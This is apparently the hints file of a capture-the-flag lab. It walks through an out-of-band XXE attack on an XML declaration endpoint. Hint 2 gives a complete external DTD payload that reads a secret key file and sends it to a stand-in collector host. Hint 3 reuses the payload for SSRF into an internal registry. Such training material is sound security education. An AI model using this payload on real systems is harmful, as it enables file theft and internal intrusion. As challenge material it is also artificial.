# Hints

1. (cost 30) `POST /declare` parses your declaration XML with a `DOCTYPE` and external entities, but the response never echoes the parsed document — in-band XXE will not work. You need an **out-of-band** channel. The range has no internet, so use the built-in OOB sandbox: `PUT /oob/dtd` (served as `http://attacker.oob.internal/evil.dtd`) and `GET /oob/log` (the collector at `http://collector.oob.internal/log`).

2. (cost 60) Publish an external DTD with a nested parameter entity:
   ```
   <!ENTITY % file SYSTEM "file:///srv/customs/secret.key">
   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://collector.oob.internal/log?data=%file;'>">
   %eval;
   %exfil;
   ```
   Reference it from your declaration: `<!DOCTYPE declaration [ <!ENTITY % remote SYSTEM "http://attacker.oob.internal/evil.dtd"> %remote; ]>`. The key arrives at `GET /oob/log` (k1).

3. (cost 90) For the pivot, keep the same DTD but change `%file` to `SYSTEM "http://core-registry.internal/node"`. The parser fetches Core's internal document registry straight from the customs form — an SSRF into Core. Reaching it emits the impact (k2).
